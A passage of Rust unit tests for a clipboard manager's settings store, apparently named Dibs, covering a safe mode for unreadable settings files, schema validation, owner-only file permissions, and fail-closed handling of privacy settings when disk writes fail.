        assert_eq!(s.get_bool(crate::login_item::KEY), Some(true), "held for the session too");

        let first = s.set("clipboard.sortBy", json!("numberOfCopies")).unwrap();
        let second = s.set("clipboard.sortBy", json!("lastCopiedAt")).unwrap();

        let aside = s.unreadable().unwrap().moved_to.clone().unwrap();
        assert!(matches!(&first, Saved::StartedFresh { aside: p, .. } if *p == aside), "{first:?}");
        let said = first.warning().unwrap();
        for named in [
            "new settings file",
            &aside.display().to_string(),
            "Maximum total size: 0 (no limit)",
            "Number of items to keep: 0 (no limit)",
            "Keep deleted items recoverable for (days): 3650",
            "Launch at login: on",
            "Pause capturing, and stay paused after a restart: on",
            "removes nothing",
        ] {
            assert!(said.contains(named), "the pane is not told {named:?}: {said}");
        }
        assert!(!said.contains("Sort"), "the user's own change is not one of the values carried: {said}");
        assert!(matches!(second, Saved::Written), "said once, not on every change");
        let written: Map<String, Value> = serde_json::from_slice(&std::fs::read(&file).unwrap()).unwrap();
        assert_eq!(written["clipboard.sortBy"], json!("lastCopiedAt"));
        assert_eq!(written[crate::tray::KEY_CAPTURE_PAUSED], json!(true), "the next launch would record");

        let relaunched = Settings::load(dir.path());
        assert!(relaunched.unreadable().is_none(), "the user acted, so the new file is the settings");
        let policy = crate::store::clips::EvictionPolicy::from_settings(&relaunched);
        assert_eq!(
            policy,
            crate::store::clips::EvictionPolicy::from_settings(&s),
            "the next launch evicts by budgets the safe mode did not"
        );
        for budget in crate::store::clips::BUDGET_KEYS {
            assert_eq!(relaunched.get_i64(budget), Some(0), "{budget}");
        }
        assert_eq!(crate::store::trash::keep_days(&relaunched), 3650, "deleted items erased at 7 days");
        assert_eq!(relaunched.get_bool(crate::login_item::KEY), Some(true), "the login item would be deleted");
        assert_eq!(relaunched.get_bool(crate::tray::KEY_CAPTURE_PAUSED), Some(true));
        // Written down, they are the user's to change like any other.
        relaunched.set(crate::tray::KEY_CAPTURE_PAUSED, json!(false)).unwrap();
        relaunched.set("clipboard.maxTotalBytes", json!(2_147_483_648i64)).unwrap();
        let again = Settings::load(dir.path());
        assert_eq!(again.get_bool(crate::tray::KEY_CAPTURE_PAUSED), Some(false));
        assert_eq!(again.get_i64("clipboard.maxTotalBytes"), Some(2_147_483_648));
    }

    /// The change the review named: resuming capture from the menu bar is a change too, and the
    /// file it started held the resume alone.
    #[test]
    fn resuming_capture_in_the_safe_mode_still_keeps_the_history_whole_at_the_next_launch() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("settings.json"), b"{,}").unwrap();
        let s = Settings::load(dir.path());
        s.set(crate::tray::KEY_CAPTURE_PAUSED, json!(false)).unwrap();

        let relaunched = Settings::load(dir.path());
        assert_eq!(relaunched.get_bool(crate::tray::KEY_CAPTURE_PAUSED), Some(false), "the user's own act");
        assert_eq!(relaunched.get_i64("clipboard.maxTotalBytes"), Some(0), "evicted to the 2 GiB default");
        assert_eq!(crate::store::trash::keep_days(&relaunched), 3650);
        // Not held, because nothing said a login item was registered: the default is then right.
        assert_eq!(relaunched.get_bool(crate::login_item::KEY), Some(false));
    }

    /// Holding a value is the safe mode's alone, and never over what the user set.
    #[test]
    fn a_value_is_held_only_in_the_safe_mode_and_never_over_the_users() {
        let dir = tempfile::tempdir().unwrap();
        let ordinary = Settings::load(dir.path());
        ordinary.hold_in_safe_mode(crate::login_item::KEY, json!(true));
        assert_eq!(ordinary.get_bool(crate::login_item::KEY), Some(false));

        std::fs::write(dir.path().join("settings.json"), b"{,}").unwrap();
        let safe = Settings::load(dir.path());
        safe.set(crate::login_item::KEY, json!(false)).unwrap();
        safe.hold_in_safe_mode(crate::login_item::KEY, json!(true));
        assert_eq!(safe.get_bool(crate::login_item::KEY), Some(false), "held over the user's own switch");
    }

    /// Moved aside, and then nothing written — the user changed nothing, or the write failed.
    /// The next launch found no file and came up at the defaults, capture on, with no alert.
    /// The moved-aside file's presence keeps the safe mode until a new file exists.
    #[test]
    fn a_launch_after_an_unreadable_one_with_nothing_saved_is_still_in_the_safe_mode() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("settings.json"), b"{,}").unwrap();
        let first = Settings::load(dir.path());
        let aside = first.unreadable().unwrap().moved_to.clone().unwrap();
        drop(first);

        let again = Settings::load(dir.path());

        let problem = again.unreadable().expect("the next launch forgot the file it could not read");
        assert_eq!(problem.moved_to.as_deref(), Some(aside.as_path()));
        assert_eq!(again.get_bool(crate::tray::KEY_CAPTURE_PAUSED), Some(true));
        assert_eq!(std::fs::read(&aside).unwrap(), b"{,}");
    }

    /// Every way a file that is there can fail to read is the same case. An empty file holds no
    /// settings, as no file does: nothing to lose, so it is a first launch, not a safe mode.
    #[test]
    fn invalid_utf8_or_a_value_that_is_not_an_object_is_unreadable_and_an_empty_file_is_not() {
        for contents in [&b"\xff\xfe{}"[..], &b"[]"[..]] {
            let dir = tempfile::tempdir().unwrap();
            std::fs::write(dir.path().join("settings.json"), contents).unwrap();
            let s = Settings::load(dir.path());
            let aside = s.unreadable().and_then(|u| u.moved_to.clone()).expect("moved aside");
            assert_eq!(std::fs::read(aside).unwrap(), contents);
            assert_eq!(s.get_bool(crate::tray::KEY_CAPTURE_PAUSED), Some(true));
        }
        for empty in [&b""[..], &b" \n"[..]] {
            let dir = tempfile::tempdir().unwrap();
            std::fs::write(dir.path().join("settings.json"), empty).unwrap();
            let s = Settings::load(dir.path());
            assert!(s.unreadable().is_none(), "{empty:?}");
            assert_eq!(s.get_bool(crate::tray::KEY_CAPTURE_PAUSED), Some(false));
        }
        let dir = tempfile::tempdir().unwrap();
        let first = Settings::load(dir.path());
        assert!(first.unreadable().is_none());
        assert_eq!(first.get_bool(crate::tray::KEY_CAPTURE_PAUSED), Some(false));
    }

    /// When the file cannot be moved aside it is the user's only copy, so no `set` may write
    /// over it — even after the directory becomes writable again later in the session. The
    /// value is in effect, and the error says it was not saved. The fixture makes the directory
    /// unwritable (0500) for the launch alone.
    #[cfg(unix)]
    #[test]
    fn an_unreadable_settings_file_that_cannot_be_moved_is_never_written_over() {
        use std::os::unix::fs::PermissionsExt;
        let chmod = |p: &Path, m: u32| std::fs::set_permissions(p, std::fs::Permissions::from_mode(m)).unwrap();
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("settings.json");
        let original: &[u8] = br#"{"clipboard.ignoredApps": ["com.example.vault"],}"#;
        std::fs::write(&file, original).unwrap();
        chmod(dir.path(), 0o500);
        let s = Settings::load(dir.path());
        chmod(dir.path(), 0o700);

        let refused = s.set("clipboard.sortBy", json!("numberOfCopies"));

        assert!(matches!(refused, Err(SettingsError::NotSaved(_))), "{refused:?}");
        assert_eq!(std::fs::read(&file).unwrap(), original, "the user's file was written over");
        assert_eq!(s.unreadable().unwrap().moved_to, None);
        assert_eq!(s.get_str("clipboard.sortBy").as_deref(), Some("numberOfCopies"), "and it is in effect");
        assert_eq!(s.get_bool(crate::tray::KEY_CAPTURE_PAUSED), Some(true));
    }

    #[test]
    fn every_schema_entry_has_a_default_matching_its_kind() {
        for def in SCHEMA.iter() {
            let ok = match def.kind {
                SettingKind::Bool => def.default.is_boolean(),
                SettingKind::Int { .. } => def.default.is_i64(),
                SettingKind::Enum(_) => def.default.is_string(),
                SettingKind::Text | SettingKind::Hotkey | SettingKind::Color => {
                    def.default.is_string()
                }
                SettingKind::LongText { max_chars } => {
                    def.default.as_str().is_some_and(|s| s.chars().count() <= max_chars)
                }
                SettingKind::StringList => def.default.is_array(),
            };
            assert!(
                ok,
                "{}: default {:?} does not match kind {:?}",
                def.key, def.default, def.kind
            );
        }
    }

    #[test]
    fn enum_defaults_are_members_of_their_variant_list() {
        for def in SCHEMA.iter() {
            if let SettingKind::Enum(variants) = def.kind {
                let d = def.default.as_str().unwrap();
                assert!(
                    variants.contains(&d),
                    "{}: default '{d}' not in {variants:?}",
                    def.key
                );
            }
        }
    }

    #[test]
    fn schema_keys_are_unique() {
        let mut seen = std::collections::HashSet::new();
        for def in SCHEMA.iter() {
            assert!(seen.insert(def.key), "duplicate settings key: {}", def.key);
        }
    }

    #[test]
    fn unset_keys_fall_back_to_the_schema_default() {
        let dir = tempfile::tempdir().unwrap();
        let s = Settings::load(dir.path());
        // An unset key reads as the schema's default. `historySize`'s was 999 —
        // the user's Maccy value, spec §7.4 — and is 0, unlimited, since the history
        // was measured holding a million clips (`settings/schema.rs`). Asserted as a
        // number and not as "whatever the schema says", because the point is that
        // the store does not substitute a value of its own.
        assert_eq!(s.get_i64("clipboard.historySize"), Some(0));
        assert_eq!(s.get_str("clipboard.searchMode").as_deref(), Some("fuzzy"));
    }

    #[test]
    fn set_persists_across_a_reload() {
        let dir = tempfile::tempdir().unwrap();
        {
            let s = Settings::load(dir.path());
            s.set("clipboard.historySize", serde_json::json!(250))
                .unwrap();
        }
        let reloaded = Settings::load(dir.path());
        assert_eq!(reloaded.get_i64("clipboard.historySize"), Some(250));
    }

    #[test]
    fn set_rejects_an_unknown_key() {
        let dir = tempfile::tempdir().unwrap();
        let s = Settings::load(dir.path());
        assert!(matches!(
            s.set("nope.notReal", serde_json::json!(1)),
            Err(SettingsError::UnknownKey(_))
        ));
    }

    #[test]
    fn set_rejects_a_value_of_the_wrong_type() {
        let dir = tempfile::tempdir().unwrap();
        let s = Settings::load(dir.path());
        assert!(matches!(
            s.set("clipboard.historySize", serde_json::json!("lots")),
            Err(SettingsError::WrongType { .. })
        ));
    }

    #[test]
    fn set_rejects_an_int_outside_its_range() {
        let dir = tempfile::tempdir().unwrap();
        let s = Settings::load(dir.path());
        // clipboard.historySize's range is 0..=1_000_000 (spec §15.5.1; 0
        // means unlimited), so the out-of-range probe must be negative, not
        // 0 — the plan's original sketch predates that widened range.
        assert!(matches!(
            s.set("clipboard.historySize", serde_json::json!(-1)),
            Err(SettingsError::OutOfRange { .. })
        ));
    }

    #[test]
    fn every_surface_id_hotkey_key_resolves_to_a_schema_entry() {
        // contracts.rs is frozen and defines SurfaceId::hotkey_setting_key()
        // independently of this schema. If a surface is added there with no
        // matching SettingDef here, it would exist with no bindable hotkey —
        // this guards against that class of bug.
        for surface in [SurfaceId::Clipboard, SurfaceId::Ask, SurfaceId::Settings] {
            let key = surface.hotkey_setting_key();
            assert!(
                SCHEMA.iter().any(|d| d.key == key),
                "{surface:?}: no schema entry for hotkey key '{key}'"
            );
        }
    }

    /// `settings.json` holds `clipboard.ignoredApps` — the user's own list of the
    /// apps they do not trust Dibs with — and the `ai.*` keys. Measured 0644 on
    /// the user's disk before this. The write is a temp file renamed into place, so
    /// it is the temp file's mode that ends up on `settings.json`.
    #[cfg(unix)]
    #[test]
    fn the_settings_file_is_written_owner_only() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        crate::private_files::assert_the_default_would_be_loose(dir.path());
        let s = Settings::load(dir.path());

        s.set("clipboard.ignoredApps", serde_json::json!(["com.example.vault"])).unwrap();

        let mode = std::fs::metadata(dir.path().join("settings.json"))
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(mode & 0o777, 0o600);
    }

    /// An arrow key held on a segmented control, or the selected colour picked again,
    /// asks for the value the setting already holds. Each write is two `F_FULLFSYNC`s,
    /// with every later write waiting its turn behind it, and one that would leave the file
    /// byte-for-byte as it is buys nothing. The file is overwritten behind the store's back first, so any write at
    /// all would show.
    #[test]
    fn writing_the_value_a_setting_already_holds_does_not_touch_the_file() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("settings.json");
        let s = Settings::load(dir.path());
        let key = "clipboard.sortBy";
        assert!(matches!(s.set(key, json!("numberOfCopies")).unwrap(), Saved::Written));
        std::fs::write(&file, b"{\"marker\": true}").unwrap();

        let again = s.set(key, json!("numberOfCopies")).unwrap();

        assert!(matches!(again, Saved::Unchanged), "{again:?}");
        assert_eq!(std::fs::read(&file).unwrap(), b"{\"marker\": true}");
        assert!(matches!(s.set(key, json!("lastCopiedAt")).unwrap(), Saved::Written));
        assert!(std::fs::read_to_string(&file).unwrap().contains("lastCopiedAt"));
    }

    /// A value the disk refused is in effect for the session, and the error says so.
    ///
    /// This premise is the opposite of the one this test was first written with, and
    /// deliberately. Holding a refused value back from memory kept memory and disk in
    /// agreement, but made privacy fail open: an app the user had just added to
    /// `clipboard.ignoredApps` went on being recorded, and a refused pause resumed
    /// capture within one poller tick (`tray::a_pause_the_disk_refused_to_save_…`). A
    /// privacy key must fail closed. What is given up is only that the value lasts until
    /// Dibs quits, which is exactly what the message says. The fixture is a directory
    /// its owner cannot write (0500), so the temp file is refused before any rename.
    #[cfg(unix)]
    #[test]
    fn a_setting_the_disk_refused_is_in_effect_for_the_session_and_says_it_was_not_saved() {
        use std::os::unix::fs::PermissionsExt;
        let chmod = |p: &Path, m: u32| std::fs::set_permissions(p, std::fs::Permissions::from_mode(m)).unwrap();
        let dir = tempfile::tempdir().unwrap();
        let s = Settings::load(dir.path());
        s.set("clipboard.ignoredApps", json!(["com.example.notes"])).unwrap();
        chmod(dir.path(), 0o500);

        let refused = s.set("clipboard.ignoredApps", json!(["com.example.notes", "com.example.vault"]));
        chmod(dir.path(), 0o700);

        assert!(matches!(refused, Err(SettingsError::NotSaved(_))), "{refused:?}");
        let said = refused.unwrap_err().to_string();
        assert!(said.starts_with("in effect for this session, but could not be saved"), "{said}");
        assert_eq!(
            s.get_string_list("clipboard.ignoredApps").unwrap(),
            ["com.example.notes", "com.example.vault"],
            "the app the user just excluded would still be recorded"
        );
        assert_eq!(
            Settings::load(dir.path()).get_string_list("clipboard.ignoredApps").unwrap(),
            ["com.example.notes"],
            "and the file is as it was, which is what the message says"
        );
    }

    /// The `Unchanged` short-circuit compares against memory, and after a refused
    /// write memory is ahead of the file. Without knowing that, the user's retry of
    /// the same value — the obvious thing to do once the disk has room — would be
    /// skipped as unchanged and never reach the disk.
    #[cfg(unix)]
    #[test]
    fn retrying_a_value_the_disk_refused_writes_it() {
        use std::os::unix::fs::PermissionsExt;
        let chmod = |p: &Path, m: u32| std::fs::set_permissions(p, std::fs::Permissions::from_mode(m)).unwrap();
        let dir = tempfile::tempdir().unwrap();
        let s = Settings::load(dir.path());
        chmod(dir.path(), 0o500);
        assert!(s.set("clipboard.capturePaused", json!(true)).is_err());
        chmod(dir.path(), 0o700);

        let retried = s.set("clipboard.capturePaused", json!(true)).unwrap();

        assert!(matches!(retried, Saved::Written), "{retried:?}");
        assert_eq!(Settings::load(dir.path()).get_bool("clipboard.capturePaused"), Some(true));
        assert!(matches!(s.set("clipboard.capturePaused", json!(true)).unwrap(), Saved::Unchanged));
    }

    /// After the rename the new file is in place, and only the flush that makes the
    /// rename survive a power loss failed. So the value is in effect, and what the user
    /// is told is that — not "failed to write settings", which would be false, and not
    /// an `Err`, which would also stop `set_setting` re-registering a hotkey it has just
    /// stored. The fixture is a directory its owner can write and enter but not read
    /// (0300): the rename succeeds, and opening the directory for its flush does not.
    #[cfg(unix)]
    #[test]
    fn a_setting_whose_rename_could_not_be_flushed_is_in_effect_and_says_exactly_that() {
        use std::os::unix::fs::PermissionsExt;
        let chmod = |p: &Path, m: u32| std::fs::set_permissions(p, std::fs::Permissions::from_mode(m)).unwrap();
        let dir = tempfile::tempdir().unwrap();
        let s = Settings::load(dir.path());
        chmod(dir.path(), 0o300);

        let saved = s.set("clipboard.historySize", json!(300));
        chmod(dir.path(), 0o700);

        let saved = saved.expect("the value is on disk, so this is not a failed write");
        assert!(matches!(saved, Saved::NotFlushed(_)), "{saved:?}");
        assert_eq!(s.get_i64("clipboard.historySize"), Some(300));
        assert_eq!(Settings::load(dir.path()).get_i64("clipboard.historySize"), Some(300));
        let said = saved.warning().expect("something for the settings pane to show");
        assert!(said.starts_with("Saved") && said.contains("power loss"), "{said}");
        assert!(Saved::Written.warning().is_none() && Saved::Unchanged.warning().is_none());

        // The rename was not confirmed, so the same value again is a retry, not a no-op.
        assert!(matches!(s.set("clipboard.historySize", json!(300)).unwrap(), Saved::Written));
    }
}
